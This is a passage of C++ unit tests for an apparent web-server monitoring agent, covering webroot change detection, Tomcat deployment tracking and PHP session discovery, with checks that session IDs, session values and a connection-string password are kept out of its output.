  write(root + "/index.php", "<?php echo 'hello, changed'; ?>");
  write(root + "/upload.jpg", "not watched");
  auto r = c.scan_webroot(wall_now_ms(), sink);
  CHECK_EQ(r["new"].get<int>(), 1);
  CHECK_EQ(r["modified"].get<int>(), 1);
  CHECK_EQ(r["deleted"].get<int>(), 0);
  auto d = drain(sink);
  CHECK_EQ(d.count("web.baseline.created"), 0u);
  const Event* added = d.first("web.file.new");
  CHECK(added != nullptr);
  if (added) {
    CHECK_EQ(added->severity, 10);
    CHECK(added->fields["suspicious"].get<bool>());
    CHECK_EQ(added->fields["path"].get<std::string>(), root + "/inc/deep/x.php");
    CHECK_EQ(added->fields["sha256"].get<std::string>().size(), 64u);
  }
  const Event* changed = d.first("web.file.modified");
  CHECK(changed != nullptr);
  if (changed) {
    CHECK_EQ(changed->severity, 6);
    CHECK(!changed->fields["suspicious"].get<bool>());
  }

  std::filesystem::remove(root + "/inc/deep/x.php");
  auto r2 = c.scan_webroot(wall_now_ms(), sink);
  CHECK_EQ(r2["deleted"].get<int>(), 1);
  auto d2 = drain(sink);
  CHECK_EQ(d2.count("web.file.deleted"), 1u);
  CHECK_EQ(d2.events.size(), 1u);

  auto r3 = c.scan_webroot(wall_now_ms(), sink);
  CHECK_EQ(drain(sink).events.size(), 0u);
  CHECK_EQ(r3["new"].get<int>(), 0);

  /* Over max_files the walk stops and nothing is reported deleted. */
  cfg.max_files = 2;
  WebStatusCollector small("php-apache", cfg, &st, state);
  auto r4 = small.scan_webroot(wall_now_ms(), sink);
  CHECK(r4["truncated"].get<bool>());
  CHECK_EQ(drain(sink).count("web.file.deleted"), 0u);

  std::filesystem::remove_all(root);
  std::filesystem::remove_all(state);
}

TEST_CASE("web-status: tomcat deployments") {
  WebConfig cfg;
  StateStore st("");
  WebStatusCollector c("java-tomcat", cfg, &st, "");
  Sink sink;
  std::vector<TomcatApp> apps = {{"/", "running", 0, "ROOT"}, {"/manager", "running", 1, "manager"}};
  c.tomcat_apps(apps, 1, sink);
  CHECK_EQ(drain(sink).events.size(), 0u);

  apps.push_back({"/evil", "running", 0, "evil"});
  c.tomcat_apps(apps, 2, sink);
  auto d = drain(sink);
  CHECK_EQ(d.count("web.tomcat.app.deployed"), 1u);
  if (auto* e = d.first("web.tomcat.app.deployed")) {
    CHECK_EQ(e->fields["path"].get<std::string>(), std::string("/evil"));
  }

  apps.pop_back();
  apps[1].state = "stopped";
  auto list = c.tomcat_apps(apps, 3, sink);
  auto d2 = drain(sink);
  CHECK_EQ(d2.count("web.tomcat.app.undeployed"), 1u);
  CHECK_EQ(d2.count("web.tomcat.app.state"), 1u);
  CHECK_EQ(list.size(), 2u);
}

/* ---------------- PHP discovery and session names ---------------- */

namespace {

void mkfile(const std::string& path, const std::string& text) {
  std::filesystem::create_directories(std::filesystem::path(path).parent_path());
  write(path, text);
}

}

TEST_CASE("php: ini and pool files") {
  php::SessionIni s;
  php::parse_ini_session("[Session]\n"
                         "; session.save_path = \"/nope\"\n"
                         "session.save_handler = files\n"
                         "session.save_path = \"2;0700;/var/lib/php/deep\"\n"
                         "session.gc_maxlifetime = 7200 ; two hours\n"
                         "session.serialize_handler=php_serialize\n",
                         s);
  CHECK_EQ(s.save_handler, std::string("files"));
  CHECK_EQ(s.save_path, std::string("2;0700;/var/lib/php/deep"));
  CHECK_EQ(s.lifetime, 7200);
  CHECK_EQ(s.serialize_handler, std::string("php_serialize"));

  auto pools = php::parse_pool_conf("[global]\nlisten = /nope\n"
                                    "[www]\nlisten = /run/php/php8.3-fpm.sock\n"
                                    "[shop]\nlisten = /run/php/$pool.sock\n"
                                    "php_admin_value[session.save_path] = /var/lib/php/$pool\n"
                                    "php_value[session.gc_maxlifetime] = 600\n");
  CHECK_EQ(pools.size(), 2u);
  if (pools.size() == 2) {
    CHECK_EQ(pools[0].name, std::string("www"));
    CHECK(pools[0].session.save_path.empty());
    CHECK_EQ(pools[1].listen, std::string("/run/php/shop.sock"));
    CHECK_EQ(pools[1].session.save_path, std::string("/var/lib/php/shop"));
    CHECK_EQ(pools[1].session.lifetime, 600);
  }

  int depth = -1;
  CHECK_EQ(php::save_dir("2;0700;/var/lib/php/deep", depth), std::string("/var/lib/php/deep"));
  CHECK_EQ(depth, 2);
  CHECK_EQ(php::save_dir("1;/x", depth), std::string("/x"));
  CHECK_EQ(depth, 1);
  CHECK_EQ(php::save_dir("/y", depth), std::string("/y"));
  CHECK_EQ(depth, 0);
}

TEST_CASE("php: discovery on a fake root") {
  auto root = temp_dir("phproot");
  mkfile(root + "/etc/php/8.3/fpm/php.ini", "session.gc_maxlifetime = 3600\n");
  mkfile(root + "/etc/php/8.3/fpm/conf.d/90-local.ini", "session.serialize_handler = php_binary\n");
  mkfile(root + "/etc/php/8.3/cli/php.ini", "");
  mkfile(root + "/etc/php/8.3/fpm/pool.d/www.conf", "[www]\nlisten = /run/php/php8.3-fpm.sock\n");
  mkfile(root + "/etc/php/8.3/fpm/pool.d/cache.conf",
         "[cache]\nlisten = /run/php/cache.sock\n"
         "php_admin_value[session.save_handler] = redis\n"
         "php_admin_value[session.save_path] = \"tcp://127.0.0.1:6379?auth=Pw-in-path\"\n");
  mkfile(root + "/usr/sbin/php-fpm8.3", "");
  mkfile(root + "/etc/php/7.4/apache2/php.ini", "session.save_path = /var/lib/php/old\n");
  mkfile(root + "/usr/lib/apache2/modules/libphp7.4.so", "");
  mkfile(root + "/etc/apache2/mods-enabled/php7.4.load", "");
  mkfile(root + "/etc/php/README", "");

  auto found = php::discover(root);
  CHECK_EQ(found.size(), 2u);
  if (found.size() == 2) {
    CHECK_EQ(found[0].version, std::string("7.4"));
    CHECK(found[0].apache_enabled);
    CHECK_EQ(found[1].version, std::string("8.3"));
    CHECK(found[1].sapis == std::vector<std::string>({"fpm", "cli"}));
    CHECK_EQ(found[1].fpm_binary, std::string("/usr/sbin/php-fpm8.3"));
    CHECK_EQ(found[1].pools.size(), 2u);
    CHECK_EQ(found[1].fpm.lifetime, 3600);
    CHECK_EQ(found[1].fpm.serialize_handler, std::string("php_binary"));
    CHECK_EQ(found[1].fpm.save_path, std::string("/var/lib/php/sessions"));
  }
  /* A connection string can hold a password: only folders are sent. */
  const std::string dump = php::discovery_json(found).dump();
  CHECK(dump.find("Pw-in-path") == std::string::npos);
  CHECK(dump.find("\"save_handler\":\"redis\"") != std::string::npos);

  auto all = php::targets(found, {});
  CHECK_EQ(all.size(), 3u);
  if (all.size() == 3) {
    CHECK_EQ(all[0].path, std::string("/var/lib/php/old"));
    CHECK(all[0].pools == std::vector<std::string>({"7.4/apache"}));
    CHECK(all[1].path.empty());
    CHECK(all[1].note.find("redis") != std::string::npos);
    CHECK_EQ(all[2].path, std::string("/var/lib/php/sessions"));
    CHECK(all[2].pools == std::vector<std::string>({"8.3/www"}));
    CHECK_EQ(all[2].lifetime, 3600);
  }
  auto only = php::targets(found, {"7.4"});
  CHECK_EQ(only.size(), 1u);
  std::filesystem::remove_all(root);
}

TEST_CASE("php: session variable names, never values") {
  std::vector<std::string> names;
  CHECK(php::session_var_names("user|s:5:\"alice\";cart|a:2:{i:0;s:1:\"x\";i:1;O:8:\"stdClass\":1:{s:1:\"a\";i:1;}}"
                               "flag|b:1;n|N;f|d:0.5;!gone|",
                               "php", names));
  CHECK(names == std::vector<std::string>({"user", "cart", "flag", "n", "f", "gone"}));

  CHECK(php::session_var_names("a:2:{s:4:\"user\";s:3:\"bob\";i:7;i:1;}", "php_serialize", names));
  CHECK(names == std::vector<std::string>({"user", "7"}));

  CHECK(php::session_var_names(std::string("\x04user") + "s:3:\"bob\";", "php_binary", names));
  CHECK(names == std::vector<std::string>({"user"}));

  /* Written by another handler than the configured one. */
  CHECK(php::session_var_names("a:1:{s:2:\"id\";i:5;}", "php", names));
  CHECK(names == std::vector<std::string>({"id"}));

  CHECK(php::session_var_names("", "php", names));
  CHECK(names.empty());
  CHECK(!php::session_var_names("\x8f\x01garbage that is no session", "php", names));
  CHECK(!php::session_var_names("user|s:99:\"short\";", "php", names));

  CHECK(php::session_var_names(std::string(80, 'k') + "|i:1;b\x01" + "c|i:2;", "php", names));
  CHECK_EQ(names.size(), 2u);
  CHECK(names.size() == 2 && names[0].size() == 64 && names[1] == "b?c");

  std::string many;
  for (int i = 0; i < 70; ++i) many += "v" + std::to_string(i) + "|i:" + std::to_string(i) + ";";
  CHECK(php::session_var_names(many, "php", names));
  CHECK_EQ(names.size(), php::kMaxVars);

  CHECK_EQ(php::session_hash("abc").size(), 12u);
  CHECK(php::session_hash("abc") != php::session_hash("abd"));
}

TEST_CASE("web-status: PHP session list") {
  auto root = temp_dir("phplist");
  mkfile(root + "/etc/php/8.3/fpm/php.ini", "session.gc_maxlifetime = 3600\n");
  mkfile(root + "/etc/php/8.3/fpm/pool.d/www.conf",
         "[www]\nlisten = /run/php/www.sock\nphp_value[session.save_path] = /srv/sess\n");
  mkfile(root + "/usr/sbin/php-fpm8.3", "");
  mkfile(root + "/srv/sess/sess_ZqSecretIdOne", "user|s:5:\"alice\";role|s:5:\"admin\";");
  mkfile(root + "/srv/sess/sess_ZqSecretIdTwo", "");
  age(root + "/srv/sess/sess_ZqSecretIdTwo", 60);
  mkfile(root + "/srv/sess/sess_ZqSecretIdOld", "x|i:1;");
  age(root + "/srv/sess/sess_ZqSecretIdOld", 7200);

  WebConfig cfg;
  StateStore st("");
  WebStatusCollector c("php-nginx", cfg, &st, "", root);
  Sink sink;
  auto a = c.php_sessions(wall_now_ms(), sink);
  CHECK(a["ok"].get<bool>());
  CHECK_EQ(a["active"].get<int>(), 2);
  CHECK_EQ(a["targets"].size(), 1u);
  CHECK_EQ(a["list"].size(), 2u);
  if (a["list"].size() == 2) {
    const auto& r = a["list"][0];
    CHECK_EQ(r["id"].get<std::string>(), php::session_hash("ZqSecretIdOne"));
    CHECK(r["vars"] == json::array({"user", "role"}));
    CHECK(r["vars_ok"].get<bool>());
    CHECK(r["pools"] == json::array({"8.3/www"}));
    CHECK(r["versions"] == json::array({"8.3"}));
    CHECK_EQ(r["size"].get<int>(), 34);
    CHECK_EQ(r["path"].get<std::string>(), std::string("/srv/sess"));
    CHECK(a["list"][1]["vars"].empty());
  }
  const std::string dump = a.dump();
  CHECK(dump.find("ZqSecret") == std::string::npos);
  CHECK(dump.find("alice") == std::string::npos);
  CHECK(dump.find("admin") == std::string::npos);

  /* A session that shows up later has a created time either way. */
  mkfile(root + "/srv/sess/sess_ZqSecretIdNew", "");
  auto b = c.php_sessions(wall_now_ms(), sink);
  CHECK_EQ(b["created"].get<int>(), 1);
  bool has_created = false;
  for (const auto& r : b["list"]) {
    if (r["id"] == php::session_hash("ZqSecretIdNew")) has_created = r.contains("created_ms");
  }
  CHECK(has_created);
  auto inv = c.php_inventory();
  CHECK_EQ(inv["installs"].size(), 1u);
  CHECK(inv["watched"].empty());

  /* A version that is not on the host: the default folder, which is missing. */
  cfg.php_versions = {"7.4"};
  WebStatusCollector other("php-nginx", cfg, &st, "", root);
  CHECK(!other.php_sessions(wall_now_ms(), sink)["ok"].get<bool>());
  std::filesystem::remove_all(root);
}
